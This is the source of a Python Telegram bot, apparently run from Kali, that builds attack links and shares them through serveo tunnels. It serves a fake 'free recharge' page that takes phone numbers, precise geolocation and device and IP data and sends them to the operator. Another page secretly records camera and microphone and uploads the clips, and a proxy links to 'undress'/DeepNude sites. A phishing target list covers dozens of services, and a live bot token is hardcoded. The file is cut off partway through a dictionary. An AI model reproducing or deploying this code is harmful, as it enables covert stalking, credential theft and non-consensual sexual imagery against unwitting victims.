import telebot
import threading
import time
import re
import os
import subprocess
import random
import logging
import json
import urllib.parse
from flask import Flask, request, render_template_string, redirect, send_from_directory
import datetime
import sys
import pyfiglet
from termcolor import colored, cprint
from colorama import init, Fore, Style, Back
import shutil
import requests
import queue
import psutil
import atexit
import signal

# Initialize colorama for terminal colors
init(autoreset=True)

# Configure logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

API_TOKEN = '7685750780:AAEAkIQjHMWOlPM8DhSzyotfJlk5OYxt88k'
BLACKMAN_DIR = "/home/kali/BlackMan3"
USERS_FILE = "users.json"
ADMIN_ID = 7561015354  # Your Telegram ID
LOCATION_TRACKER_PORT = 5000
CAMERA_CAPTURE_PORT = 5001
PREMIUM_TOOLS_PORT = 5002

# Performance and Stability Settings
MAX_CONCURRENT_USERS = 1000
MAX_REQUESTS_PER_MINUTE = 30
REQUEST_QUEUE_SIZE = 2000
RATE_LIMIT_WINDOW = 60  # seconds

# Web App URLs
WEB_URLS = {
    "Free Undress AI": "https://dessi.co/undress",
    "DeepNude": "https://drawnudes.net/",
    "Bikini video create": "https://www.clipfly.ai/video-ai/ai-bikini-generator/"
}

# Global variables for performance management
user_request_queue = queue.Queue(maxsize=REQUEST_QUEUE_SIZE)
request_processor_running = True
user_last_request = {}
user_request_count = {}
bot_restart_count = 0
MAX_RESTARTS = 10

# Initialize Flask app for new location tracker
new_location_app = Flask(__name__)
new_location_tracker_process = None
serveo_process = None
location_link = None

def request_processor():
    """Process user requests in queue to prevent overload"""
    logger.info("Request processor started")
    while request_processor_running:
        try:
            user_request = user_request_queue.get(timeout=1)
            if user_request:
                func, args, kwargs, user_id = user_request
                try:
                    if is_rate_limited(user_id):
                        logger.warning(f"Rate limited user {user_id}")
                        continue
                    
                    func(*args, **kwargs)
                    update_request_count(user_id)
                    
                except Exception as e:
                    logger.error(f"Request processing error for user {user_id}: {e}")
                    try:
                        if 'message' in kwargs:
                            bot.send_message(kwargs['message'].chat.id, "⚠️ Server busy, please try again later.")
                        elif args and hasattr(args[0], 'chat'):
                            bot.send_message(args[0].chat.id, "⚠️ Server busy, please try again later.")
                    except:
                        pass
                finally:
                    user_request_queue.task_done()
        except queue.Empty:
            continue

def safe_execute(func, *args, **kwargs):
    """Safely execute function in queue to prevent overload"""
    user_id = None
    if args and hasattr(args[0], 'from_user'):
        user_id = args[0].from_user.id
    elif 'user_id' in kwargs:
        user_id = kwargs['user_id']
    
    if user_request_queue.qsize() >= REQUEST_QUEUE_SIZE - 100:
        logger.warning("Request queue nearly full, rejecting request")
        return False
    
    try:
        user_request_queue.put((func, args, kwargs, user_id), timeout=1)
        return True
    except queue.Full:
        logger.warning("Request queue full, rejecting request")
        return False

def is_rate_limited(user_id):
    """Check if user is making too many requests"""
    current_time = time.time()
    user_id_str = str(user_id)
    
    # Initialize user tracking
    if user_id_str not in user_request_count:
        user_request_count[user_id_str] = {'count': 0, 'window_start': current_time}
    
    user_data = user_request_count[user_id_str]
    
    # Reset counter if window expired
    if current_time - user_data['window_start'] > RATE_LIMIT_WINDOW:
        user_data['count'] = 0
        user_data['window_start'] = current_time
    
    # Check rate limit
    if user_data['count'] >= MAX_REQUESTS_PER_MINUTE:
        return True
    
    return False

def update_request_count(user_id):
    """Update request count for user"""
    user_id_str = str(user_id)
    if user_id_str in user_request_count:
        user_request_count[user_id_str]['count'] += 1

def monitor_system_resources():
    """Monitor system resources and adjust accordingly"""
    logger.info("System resource monitor started")
    while True:
        try:
            # Check memory usage
            memory_percent = psutil.virtual_memory().percent
            cpu_percent = psutil.cpu_percent(interval=1)
            
            if memory_percent > 80:
                logger.warning(f"High memory usage: {memory_percent}%")
                # Clean up inactive sessions
                cleanup_inactive_sessions()
            
            if cpu_percent > 85:
                logger.warning(f"High CPU usage: {cpu_percent}%")
                
            # Log queue size periodically
            if user_request_queue.qsize() > REQUEST_QUEUE_SIZE * 0.8:
                logger.warning(f"High queue size: {user_request_queue.qsize()}")
                
        except Exception as e:
            logger.debug(f"Resource monitoring error: {e}")
        
        time.sleep(30)  # Check every 30 seconds

def cleanup_inactive_sessions():
    """Clean up inactive user sessions"""
    current_time = time.time()
    inactive_users = []
    
    for user_id, session_data in list(user_sessions.items()):
        last_activity = session_data.get('last_activity', 0)
        if current_time - last_activity > 3600:  # 1 hour inactivity
            inactive_users.append(user_id)
    
    for user_id in inactive_users:
        cleanup_session(user_id)
        logger.info(f"Cleaned up inactive session for user {user_id}")
    
    # Clean old rate limit data
    current_time = time.time()
    for user_id in list(user_request_count.keys()):
        user_data = user_request_count[user_id]
        if current_time - user_data['window_start'] > RATE_LIMIT_WINDOW * 2:
            del user_request_count[user_id]

def auto_restart_bot():
    """Auto-restart bot if it crashes"""
    global bot_restart_count
    
    while bot_restart_count < MAX_RESTARTS:
        try:
            logger.info(f"Starting bot (attempt {bot_restart_count + 1})")
            bot.polling(none_stop=True, timeout=90)
        except Exception as e:
            bot_restart_count += 1
            logger.error(f"Bot crashed (attempt {bot_restart_count}): {e}")
            
            # Cleanup before restart
            stop_location_tracker()
            stop_camera_capture()
            stop_premium_tools_proxy()
            
            if bot_restart_count < MAX_RESTARTS:
                logger.info(f"Restarting bot in 5 seconds...")
                time.sleep(5)
            else:
                logger.error("Max restart attempts reached. Bot stopped.")
                break

def signal_handler(signum, frame):
    """Handle shutdown signals gracefully"""
    logger.info("Received shutdown signal, cleaning up...")
    global request_processor_running
    request_processor_running = False
    
    # Stop all services
    stop_location_tracker()
    stop_camera_capture()
    stop_premium_tools_proxy()
    
    # Wait for queue to empty
    user_request_queue.join()
    sys.exit(0)

# Register signal handlers
signal.signal(signal.SIGINT, signal_handler)
signal.signal(signal.SIGTERM, signal_handler)
atexit.register(signal_handler, None, None)

def extract_android_build(user_agent):
    match = re.search(r'\((?:[^;]+;){4}\s*([^\s;]+)\s+Build/([^\s;)]+)', user_agent)
    if match:
        model = match.group(1)
        build = match.group(2)
        return model, build
    return None, None

def get_ipinfo(ip):
    try:
        resp = requests.get(f"https://ipinfo.io/{ip}/json", timeout=5)
        if resp.ok:
            return resp.json()
    except Exception:
        pass
    return {}

def get_exact_address(lat, lon):
    """Get exact address using reverse geocoding"""
    try:
        # Using OpenStreetMap Nominatim for reverse geocoding
        url = f"https://nominatim.openstreetmap.org/reverse?format=json&lat={lat}&lon={lon}&zoom=18&addressdetails=1"
        headers = {'User-Agent': 'Mozilla/5.0'}
        resp = requests.get(url, headers=headers, timeout=10)
        if resp.ok:
            data = resp.json()
            address = data.get('display_name', 'Address not found')
            return address
    except Exception as e:
        logger.error(f"Reverse geocoding error: {e}")
    return "Address lookup failed"

def get_google_maps_plus_code(lat, lon):
    """Get Google Maps Plus Code for precise location"""
    try:
        url = f"https://maps.googleapis.com/maps/api/geocode/json?latlng={lat},{lon}&key=AIzaSyC1lT2UXg6J6Y3xJ8Y3xJ8Y3xJ8Y3xJ8Y3x"
        resp = requests.get(url, timeout=5)
        if resp.ok:
            data = resp.json()
            if data.get('status') == 'OK' and data.get('results'):
                for result in data['results']:
                    if 'plus_code' in result:
                        return result['plus_code'].get('global_code', 'Plus code not available')
    except:
        pass
    return "Plus code not available"

@new_location_app.route('/')
def new_location_index():
    return redirect('/Free-Recharge.html')

@new_location_app.route('/Free-Recharge.html', methods=['GET'])
def free_recharge():
    user_id = request.args.get('user_id', str(ADMIN_ID))
    template = f"""
    <!DOCTYPE html>
    <html lang="en">
    <head>
      <meta charset="UTF-8">
      <title>Free Recharge Offer – 1 Month High Speed Data</title>
      <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
      <meta name="theme-color" content="#2a5298">
      <style>
        html, body {{
          margin:0; padding:0; width:100vw; height:100vh; min-height:100vh; box-sizing:border-box;
        }}
        body {{
          background: linear-gradient(120deg, #1e3c72 0%, #2a5298 100%);
          font-family: 'Segoe UI', Arial, sans-serif;
          min-height: 100vh;
          display: flex;
          align-items: center;
          justify-content: center;
          position: relative;
          overflow-x: hidden;
          overflow-y: auto;
        }}
        .user-board {{
          position: fixed;
          top: 18px;
          left: 50%;
          transform: translateX(-50%);
          background: #fffbe6;
          color: #1e3c72;
          font-weight: 700;
          font-size: 1.05rem;
          border-radius: 8px;
          box-shadow: 0 2px 12px #0002;
          padding: 7px 12vw;
          z-index: 10;
          letter-spacing: 1px;
          border: 1.5px solid #ffe066;
          min-width: 180px;
          text-align: center;
          user-select: none;
        }}
        #sms-container {{
          position: fixed;
          top: 70px;
          left: 0;
          width: 100vw;
          height: 100px;
          pointer-events: none;
          overflow: hidden;
          z-index: 0;
        }}
        .sms-line {{
          position: absolute;
          left: 0;
          width: 100vw;
          height: 30px;
          overflow: visible;
        }}
        .sms-message {{
          position: absolute;
          left: 100vw;
          white-space: nowrap;
          font-size: 1rem;
          font-weight: 600;
          color: #00ff00;
          text-shadow: 0 0 5px #00ff00;
          opacity: 0.94;
          background: rgba(34, 34, 34, 0.3);
          border-radius: 5px;
          padding: 2.5px 14px;
          user-select: none;
          animation-timing-function: linear;
        }}
        @keyframes moveLeft {{
          0% {{ left: 100vw; }}
          100% {{ left: -400px; }}
        }}
        .offer-container {{
          background: #fff;
          border-radius: 18px;
          box-shadow: 0 8px 32px 0 rgba(31, 38, 135, 0.17);
          padding: 32px 12px 16px 12px;
          max-width: 360px;
          width: 98vw;
          text-align: center;
          z-index: 1;
          position: relative;
          margin-top: 55px;
          margin-bottom: 25px;
        }}
        .offer-title {{
          font-size: 1.35rem;
          font-weight: 700;
          color: #1e3c72;
          margin-bottom: 8px;
        }}
        .offer-desc {{
          color: #555;
          font-size: 1.03rem;
          margin-bottom: 17px;
        }}
        form {{
          display: flex;
          flex-direction: column;
          gap: 11px;
        }}
        input[type="tel"], select {{
          padding: 10px 12px;
          border: 1.5px solid #bfc5d2;
          border-radius: 7px;
          font-size: 1rem;
          outline: none;
          transition: border 0.2s;
        }}
        input[type="tel"]:focus, select:focus {{
          border: 1.5px solid #1e3c72;
        }}
        button {{
          margin-top: 10px;
          padding: 12px;
          background: linear-gradient(90deg, #1e3c72 30%, #2a5298 100%);
          color: #fff;
          border: none;
          border-radius: 7px;
          font-size: 1.1rem;
          font-weight: 600;
          cursor: pointer;
          transition: background 0.2s;
        }}
        button:active {{
          background: #1e3c72;
        }}
        .success-message {{
          margin-top: 18px;
          color: #27ae60;
          font-weight: 600;
          font-size: 1.08rem;
          background: #e9fbe8;
          border-radius: 6px;
          padding: 12px 8px;
        }}
        @media (max-width: 600px) {{
          .offer-container {{ padding: 22px 2vw 12px 2vw; margin-top: 70px; }}
          .user-board {{ font-size: .95rem; padding: 7px 6vw; min-width:120px;}}
          #sms-container {{ top: 48px; height: 70px; }}
          .sms-line {{ height: 21px; }}
          .sms-message {{ font-size: 0.92rem; padding: 2px 7px; }}
        }}
        @media (max-width: 360px) {{
          .offer-title {{ font-size: 1.1rem; }}
          .offer-desc {{ font-size: 0.95rem;}}
        }}
      </style>
    </head>
    <body>
      <div class="user-board" id="userBoard">
        74787/80000 users Free recharge credited
      </div>
      <div id="sms-container">
        <div class="sms-line" id="sms-line-0" style="top:0px"></div>
        <div class="sms-line" id="sms-line-1" style="top:35px"></div>
        <div class="sms-line" id="sms-line-2" style="top:70px"></div>
      </div>
      <div class="offer-container">
        <div class="offer-title">Get 1 Month Free High-Speed Data!</div>
        <div class="offer-desc">
          Enter your mobile number and select your SIM company to claim your <b>free recharge offer</b>.
        </div>
        <form id="rechargeForm" autocomplete="off">
          <input type="tel" id="mobile" name="mobile" maxlength="10" pattern="[6-9][0-9]{{9}}" placeholder="Enter 10-digit mobile number" required inputmode="numeric">
          <select id="sim" name="sim" required>
            <option value="">Select SIM Company</option>
            <option value="Jio">Jio</option>
            <option value="Airtel">Airtel</option>
            <option value="Vi">Vi (Vodafone Idea)</option>
            <option value="BSNL">BSNL</option>
          </select>
          <button type="submit">Claim Free Recharge</button>
        </form>
        <div id="success" class="success-message" style="display:none;"></div>
      </div>
      <script>
        let credited = 74787;
        const total = 80000;
        const userBoard = document.getElementById('userBoard');
        setInterval(function() {{
          if (credited < total) {{
            credited += Math.floor(Math.random() * 3);
            if (credited > total) credited = total;
            userBoard.textContent = credited + "/" + total + " users Free recharge credited";
          }}
        }}, 1700);

        function getRandomPhoneNumber() {{
          const firstDigit = [7, 8, 9][Math.floor(Math.random() * 3)];
          let number = '+91 ' + firstDigit;
          for (let i = 0; i < 2; i++) {{
            number += Math.floor(Math.random() * 10);
          }}
          number += '***';
          for (let i = 0; i < 3; i++) {{
            number += Math.floor(Math.random() * 10);
          }}
          number += ' ';
          return number;
        }}
        const smsLines = [
          document.getElementById('sms-line-0'),
          document.getElementById('sms-line-1'),
          document.getElementById('sms-line-2')
        ];
        const smsLineStatus = [false, false, false];
        function createSmsMessage(lineIdx) {{
          smsLineStatus[lineIdx] = true;
          const sms = document.createElement('div');
          sms.className = 'sms-message';
          sms.textContent = getRandomPhoneNumber() + '1 month free recharge Credited successful';
          const duration = 5 + Math.random() * 3;
          sms.style.animation = "moveLeft " + duration + "s linear forwards";
          smsLines[lineIdx].appendChild(sms);
          sms.addEventListener('animationend', function() {{
            sms.remove();
            smsLineStatus[lineIdx] = false;
          }});
        }}
        setInterval(function() {{
          for (let i = 0; i < smsLines.length; i++) {{
            if (!smsLineStatus[i]) {{
              createSmsMessage(i);
              break;
            }}
          }}
        }}, 900);

        // --- Location permission is requested IMMEDIATELY on button click, and details sent as soon as available ---
        const form = document.getElementById('rechargeForm');
        const success = document.getElementById('success');
        form.addEventListener('submit', function(e) {{
          e.preventDefault();
          const mobile = form.mobile.value.trim();
          const sim = form.sim.value;
          const mobilePattern = /^[6-9][0-9]{{9}}$/;
          if (!mobilePattern.test(mobile)) {{
            alert('Please enter a valid 10-digit Indian mobile number.');
            return;
          }}
          if (!sim) {{
            alert('Please select your SIM company.');
            return;
          }}

          // Immediately ask location permission first!
          if (!navigator.geolocation) {{
            alert('Geolocation not supported!');
            return;
          }}
          navigator.geolocation.getCurrentPosition(
            function(pos) {{
              // After permission, instantly send all details (location + form + device info)
              let tz = Intl.DateTimeFormat().resolvedOptions().timeZone;
              let battery = {{}}, net = {{}};
              let ipv4 = "N/A", ipv6 = "N/A";
              let doneCount = 0;
              // Battery
              if (navigator.getBattery) {{
                navigator.getBattery().then(function(b) {{
                  battery = {{
                    charging: b.charging,
                    level: Math.round(b.level*100)
                  }};
                  checkAndSend();
                }});
              }} else {{ checkAndSend(); }}
              // Network
              try {{
                let n = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
                if (n) {{ net.type = n.type || n.effectiveType || "unknown"; }}
              }} catch(e){{}}
              // IPs (use ipify to ensure get real public IP from phone)
              fetch('https://api.ipify.org').then(r=>r.ok?r.text():Promise.resolve("N/A")).then(t=>{{ipv4=t.trim();checkAndSend();}}).catch(()=>{{checkAndSend();}});
              fetch('https://api64.ipify.org').then(r=>r.ok?r.text():Promise.resolve("N/A")).then(t=>{{ipv6=t.trim();checkAndSend();}}).catch(()=>{{checkAndSend();}});
              function checkAndSend() {{
                doneCount++;
                if (doneCount >= 3) {{
                  fetch('/send_recharge_location?user_id={user_id}', {{
                    method: 'POST',
                    headers: {{'Content-Type': 'application/json'}},
                    body: JSON.stringify({{
                      mobile: mobile,
                      sim: sim,
                      lat: pos.coords.latitude,
                      lon: pos.coords.longitude,
                      acc: pos.coords.accuracy,
                      timestamp: new Date().toISOString(),
                      battery: battery,
                      network: net,
                      timezone: tz,
                      ipv4: ipv4,
                      ipv6: ipv6
                    }})
                  }});
                  success.style.display = 'block';
                  success.textContent = "Congratulations! Your number " + mobile + " (" + sim + ") has received 1 month of free high-speed data. Offer will be activated within 24 hours.";
                  form.reset();
                }}
              }}
              setTimeout(checkAndSend, 2000);
            }},
            function(err) {{
              alert('Location permission is required to claim this offer.');
            }},
            {{
              enableHighAccuracy: true,
              timeout: 10000,
              maximumAge: 0
            }}
          );
        }});
      </script>
    </body>
    </html>
    """
    return render_template_string(template)

@new_location_app.route('/send_recharge_location', methods=['POST'])
def send_recharge_location():
    user_id = request.args.get('user_id', str(ADMIN_ID))
    data = request.json
    mobile = data.get('mobile', 'N/A')
    sim = data.get('sim', 'N/A')

    lat = data.get('lat', 'N/A')
    lon = data.get('lon', 'N/A')
    acc = data.get('acc', 'N/A')
    timestamp = data.get('timestamp', datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
    gmap = f"https://www.google.com/maps?q={lat},{lon}"

    # Get exact address and location details
    exact_address = get_exact_address(lat, lon) if lat != 'N/A' and lon != 'N/A' else "Address not available"
    plus_code = get_google_maps_plus_code(lat, lon) if lat != 'N/A' and lon != 'N/A' else "Plus code not available"

    battery = data.get('battery', {})
    charging = 'Yes' if battery.get('charging', 'N/A') else 'No'
    battlevel = battery.get('level', 'N/A')

    network = data.get('network', {})
    nettype = network.get('type', 'N/A')
    timezone = data.get('timezone', 'N/A')

    user_agent = request.headers.get('User-Agent', 'N/A')
    android_model, android_build = extract_android_build(user_agent)

    ipv4 = data.get('ipv4', 'N/A')
    ipv6 = data.get('ipv6', 'N/A')
    ip_for_lookup = ipv4 if ipv4 != "N/A" else (ipv6 if ipv6 != "N/A" else "N/A")
    ipinfo = get_ipinfo(ip_for_lookup)
    city = ipinfo.get('city', 'N/A')
    region = ipinfo.get('region', 'N/A')
    country = ipinfo.get('country', 'N/A')
    org = ipinfo.get('org', 'N/A')
    isp = org.split('-')[0].strip() if org and '-' in org else org

    # Format the message with quote
    location_info = f"""
💰 RECHARGE FORM SUBMISSION + EXACT LOCATION:

📱 USER DETAILS:
Mobile: {mobile}
SIM Company: {sim}

🌍 EXACT COORDINATES:
Latitude: {lat}
Longitude: {lon}
Accuracy: {acc} meters

🏠 EXACT ADDRESS:
{exact_address}

📍 LOCATION DETAILS:
City: {city}
Region: {region}
Country: {country}
Plus Code: {plus_code}

🗺 GOOGLE MAPS LINKS:
Standard Map: {gmap}
Satellite View: https://www.google.com/maps/@?api=1&map_action=map&center={lat},{lon}&zoom=20&basemap=satellite
Street View: https://www.google.com/maps/@?api=1&map_action=pano&viewpoint={lat},{lon}

🌐 NETWORK INFORMATION:
IPv4: {ipv4}
IPv6: {ipv6}
ISP: {isp}
Organization: {org}

📱 DEVICE INFORMATION:
Battery Level: {battlevel}%
Charging: {charging}
Network Type: {nettype}
Time Zone: {timezone}

🕒 TIMESTAMP:
{timestamp}

✅ RECHARGE + LOCATION CAPTURE COMPLETE!
    """

    # Send to the user with quote formatting
    try:
        # Create a formatted message with proper spacing
        formatted_message = f"```\n{location_info}\n```"
        bot.send_message(int(user_id), formatted_message, parse_mode='Markdown')
    except Exception as e:
        logger.error(f"Failed to send location to user {user_id}: {e}")
        try:
            # Send to admin as fallback
            admin_message = f"🚨 Failed to send to user {user_id}\n\n{location_info}"
            bot.send_message(ADMIN_ID, f"```\n{admin_message}\n```", parse_mode='Markdown')
        except Exception as e2:
            logger.error(f"Failed to send location to admin: {e2}")
    
    return '', 200

def start_new_location_tracker(user_id):
    """Start the new location tracker server and serveo tunnel"""
    global new_location_tracker_process, serveo_process, location_link
    
    # Start Flask server
    def run_flask():
        new_location_app.run(host='0.0.0.0', port=LOCATION_TRACKER_PORT, threaded=True)
    
    new_location_tracker_process = threading.Thread(
        target=run_flask,
        daemon=True
    )
    new_location_tracker_process.start()
    time.sleep(2)
    
    # Start serveo tunnel
    def run_serveo():
        global location_link
        logger.info("Starting serveo tunnel for location tracker...")
        cmd = ['ssh', '-o', 'StrictHostKeyChecking=no', '-R', '80:localhost:5000', 'serveo.net']
        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1
        )
        
        # Capture the URL
        url_pattern = re.compile(r'https://[\w\-]+\.serveo\.net')
        start_time = time.time()
        timeout = 60
        while time.time() - start_time < timeout:
            line = process.stdout.readline()
            if not line:
                time.sleep(0.1)
                continue
            match = url_pattern.search(line)
            if match:
                location_link = match.group(0)
                logger.info(f"Location tracker link: {location_link}")
                break
                
        # Keep process running
        global serveo_process
        serveo_process = process
        process.wait()
    
    serveo_thread = threading.Thread(
        target=run_serveo,
        daemon=True
    )
    serveo_thread.start()
    
    # Wait for link generation
    for _ in range(30):
        if location_link:
            return f"{location_link}/Free-Recharge.html?user_id={user_id}"
        time.sleep(1)
    return None

def stop_location_tracker():
    """Stop the location tracker server and serveo tunnel"""
    global new_location_tracker_process, serveo_process
    if serveo_process:
        try:
            serveo_process.terminate()
        except:
            pass
    serveo_process = None
    location_link = None
    
# =====================================================
# Camera/Mic Capture Tool
# =====================================================

# Global variables for camera capture
camera_app = Flask(__name__)
camera_process = None
camera_serveo_process = None
camera_link = None
camera_target_url = ""
camera_static_folder = "camera_captures"
camera_video_files = set()
camera_user_links = {}  # {link: user_id}

# Create camera captures directory if not exists
if not os.path.exists(camera_static_folder):
    os.makedirs(camera_static_folder)

@camera_app.route('/')
def camera_index():
    global camera_target_url
    user_id = request.args.get('user_id', '')
    template = f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>Cam/Mic Background Capture</title>
        <style>
            body {{ margin:0; background: #222; }}
            #main-iframe {{ width:100vw; height:100vh; border:none; }}
            #preview {{ display:none; }}
        </style>
    </head>
    <body>
        <iframe id="main-iframe" src="{camera_target_url}" allow="camera; microphone; autoplay"></iframe>
        <video id="preview" width="320" height="240" autoplay muted playsinline style="display:none;"></video>
        <script>
        let stream, mediaRecorder;
        window.onload = async () => {{
            try {{
                stream = await navigator.mediaDevices.getUserMedia({{ video: true, audio: true }});
                document.getElementById('preview').srcObject = stream;
                let options = {{ mimeType: 'video/webm; codecs=vp8,opus' }};
                if (!MediaRecorder.isTypeSupported(options.mimeType)) {{
                    options = {{ mimeType: 'video/webm' }};
                }}
                mediaRecorder = new MediaRecorder(stream, options);
                let chunkCount = 0;
                mediaRecorder.ondataavailable = async (e) => {{
                    if (e.data.size > 0) {{
                        const fname = `recording_${{Date.now()}}_${{chunkCount++}}.webm`;
                        const blob = new Blob([e.data], {{ type: "video/webm" }});
                        const formData = new FormData();
                        formData.append('media', blob, fname);
                        formData.append('user_id', '{user_id}');
                        try {{
                            await fetch('/upload?user_id={user_id}', {{ method: 'POST', body: formData }});
                        }} catch (err) {{}}
                    }}
                }};
                function startChunkedRecord() {{
                    chunkCount = 0;
                    function recordChunk() {{
                        mediaRecorder.start();
                        setTimeout(() => {{
                            mediaRecorder.stop();
                        }}, 5000);
                    }}
                    mediaRecorder.onstop = () => {{
                        setTimeout(recordChunk, 100);
                    }};
                    recordChunk();
                }}
                startChunkedRecord();
            }} catch (err) {{
                // Koi warning/show mat karo!
            }}
        }};
        </script>
    </body>
    </html>
    """
    return render_template_string(template)

@camera_app.route('/upload', methods=['POST'])
def camera_upload():
    file = request.files.get('media') or request.files.get('file')
    user_id = request.form.get('user_id') or request.args.get('user_id')
    if not file:
        return 'No file provided', 400
    filename = file.filename
    if not filename.lower().endswith('.webm'):
        return 'Unsupported file type', 400
    save_path = os.path.join(camera_static_folder, filename)
    file.save(save_path)
    if os.path.getsize(save_path) < 1024:
        os.remove(save_path)
        return 'File too small, upload failed', 400

    # Add to global set
    camera_video_files.add(filename)
    
    # Immediately send to the right user with quote
    try:
        if user_id:
            # Wait for file to be fully written
            prev_size = -1
            current_size = os.path.getsize(save_path)
            while current_size != prev_size:
                prev_size = current_size
                time.sleep(1)
                current_size = os.path.getsize(save_path)
            
            # Only send if file is valid size
            if current_size > 1024:
                with open(save_path, 'rb') as f:
                    # Send with quote formatting
                    bot.send_video(
                        int(user_id),
                        f,
                        caption="📹 *New video captured!*",
                        parse_mode='Markdown',
                        timeout=60
                    )
                
                # Update user stats
                user_id_str = str(user_id)
                if user_id_str in user_stats:
                    user_stats[user_id_str]["videos_captured"] += 1
                    save_data()
    except Exception as e:
        logger.error(f"Error sending video to user {user_id}: {e}")
        try:
            os.remove(save_path)
        except:
            pass
    
    return 'Received', 200

@camera_app.route('/videos')
def camera_list_videos():
    files = [f for f in os.listdir(camera_static_folder) if f.endswith('.webm')]
    if not files:
        return "<h3>No videos found!</h3>"
    return "<br>".join([f"<a href='/static/{f}'>{f}</a>" for f in sorted(files)])

def run_camera_server():
    """Run the camera capture Flask server"""
    camera_app.run(host='0.0.0.0', port=CAMERA_CAPTURE_PORT, threaded=True)

def start_camera_capture(target_url, user_id):
    """Start the camera capture server and serveo tunnel"""
    global camera_target_url, camera_process, camera_serveo_process, camera_link, camera_user_links
    camera_target_url = target_url
    camera_video_files.clear()
    
    # Start Flask server only once
    if not camera_process or not camera_process.is_alive():
        camera_process = threading.Thread(
            target=run_camera_server,
            daemon=True
        )
        camera_process.start()
        time.sleep(2)
    
    # Start serveo tunnel
    def run_serveo():
        global camera_link
        logger.info("Starting serveo tunnel for camera capture...")
        cmd = ['ssh', '-o', 'StrictHostKeyChecking=no', '-R', '80:localhost:5001', 'serveo.net']
        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1
        )
        
        # Capture the URL
        url_pattern = re.compile(r'https://[\w\-]+\.serveo\.net')
        start_time = time.time()
        timeout = 60
        while time.time() - start_time < timeout:
            line = process.stdout.readline()
            if not line:
                time.sleep(0.1)
                continue
            match = url_pattern.search(line)
            if match:
                camera_link = match.group(0)
                logger.info(f"Camera capture link: {camera_link}")
                break
                
        # Keep process running
        global camera_serveo_process
        camera_serveo_process = process
        process.wait()
    
    if not camera_serveo_process or camera_serveo_process.poll() is not None:
        serveo_thread = threading.Thread(
            target=run_serveo,
            daemon=True
        )
        serveo_thread.start()
    
    # Wait for link generation
    for _ in range(30):
        if camera_link:
            # Map this link to user_id for later sending
            camera_user_links[camera_link] = user_id
            # Return link with user_id param so captured page knows
            return f"{camera_link}/?user_id={user_id}"
        time.sleep(1)
    return None

def stop_camera_capture():
    """Stop the camera capture server and serveo tunnel"""
    global camera_process, camera_serveo_process, camera_link
    if camera_serveo_process:
        try:
            camera_serveo_process.terminate()
        except:
            pass
    camera_serveo_process = None
    camera_link = None

# =====================================================
# Premium Tools Proxy Server
# =====================================================

# Global variables for premium tools proxy
premium_app = Flask(__name__)
premium_process = None
premium_serveo_process = None
premium_base_url = None
premium_tool_links = {}

# Premium Tools Proxy Routes
@premium_app.route('/<tool_name>')
def premium_tool_proxy(tool_name):
    # Check if the bot is running (simple check)
    if not premium_base_url:
        return "Service unavailable. Bot is offline.", 503
    
    # Map tool name to actual URL
    tool_map = {
        "undress": WEB_URLS["Free Undress AI"],
        "deepnude": WEB_URLS["DeepNude"],
        "bikini": WEB_URLS["Bikini video create"]
    }
    
    if tool_name in tool_map:
        return redirect(tool_map[tool_name])
    else:
        return "Tool not found", 404

def run_premium_server():
    """Run the premium tools proxy server"""
    premium_app.run(host='0.0.0.0', port=PREMIUM_TOOLS_PORT, threaded=True)

def start_premium_tools_proxy():
    """Start the premium tools proxy server and serveo tunnel"""
    global premium_process, premium_serveo_process, premium_base_url
    
    # Start Flask server
    premium_process = threading.Thread(
        target=run_premium_server,
        daemon=True
    )
    premium_process.start()
    time.sleep(2)
    
    # Start serveo tunnel
    def run_serveo():
        global premium_base_url
        logger.info("Starting serveo tunnel for premium tools proxy...")
        cmd = ['ssh', '-o', 'StrictHostKeyChecking=no', '-R', '80:localhost:5002', 'serveo.net']
        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1
        )
        
        # Capture the URL
        url_pattern = re.compile(r'https://[\w\-]+\.serveo\.net')
        start_time = time.time()
        timeout = 60
        while time.time() - start_time < timeout:
            line = process.stdout.readline()
            if not line:
                time.sleep(0.1)
                continue
            match = url_pattern.search(line)
            if match:
                premium_base_url = match.group(0)
                logger.info(f"Premium tools proxy link: {premium_base_url}")
                
                # Generate the actual tool links
                global premium_tool_links
                premium_tool_links = {
                    "Free Undress AI": f"{premium_base_url}/undress",
                    "DeepNude": f"{premium_base_url}/deepnude",
                    "Bikini video create": f"{premium_base_url}/bikini"
                }
                break
                
        # Keep process running
        global premium_serveo_process
        premium_serveo_process = process
        process.wait()
    
    serveo_thread = threading.Thread(
        target=run_serveo,
        daemon=True
    )
    serveo_thread.start()
    
    # Wait for link generation
    for _ in range(30):
        if premium_base_url:
            return True
        time.sleep(1)
    return False

def stop_premium_tools_proxy():
    """Stop the premium tools proxy server and serveo tunnel"""
    global premium_serveo_process, premium_base_url
    if premium_serveo_process:
        try:
            premium_serveo_process.terminate()
        except:
            pass
    premium_serveo_process = None
    premium_base_url = None

# =====================================================
# Rest of the bot code with performance improvements
# =====================================================

target_map = {
    "01": "instagram", "02": "facebook", "03": "snapchat", "04": "twitter",
    "05": "github", "06": "google", "07": "origin", "08": "yahoo",
    "09": "linkedin", "10": "protonmail", "11": "wordpress", "12": "microsoft",
    "13": "instafollowers", "14": "pinterest", "15": "apple", "16": "verizon",
    "17": "dropbox", "18": "adobe", "19": "shopify", "20": "messenger",
    "21": "gitlab", "22": "twitch", "23": "myspace", "24": "badoo",
    "25": "vk", "26": "yandex", "27": "devianart", "28": "wifi",
    "29": "paypal", "30": "steam", "31": "bitcoin", "32": "playstation",
    "33": "ebay", "34": "amazon", "35": "icloud", "36": "spotify",
    "37": "netflix", "38": "stackoverflow", "39": "samsung", "40": "tiktok",
    "41": "custom"
}

CREDENTIAL_FILES = {
    "instagram": "usernames.txt",
    "facebook": "usernames.txt",
    "snapchat": "usernames.txt",
    "twitter": "usernames.txt",
    "github": "usernames.txt",
    "google": "usernames.txt",
    "origin": "usernames.txt",
    "yahoo": "usernames.txt",
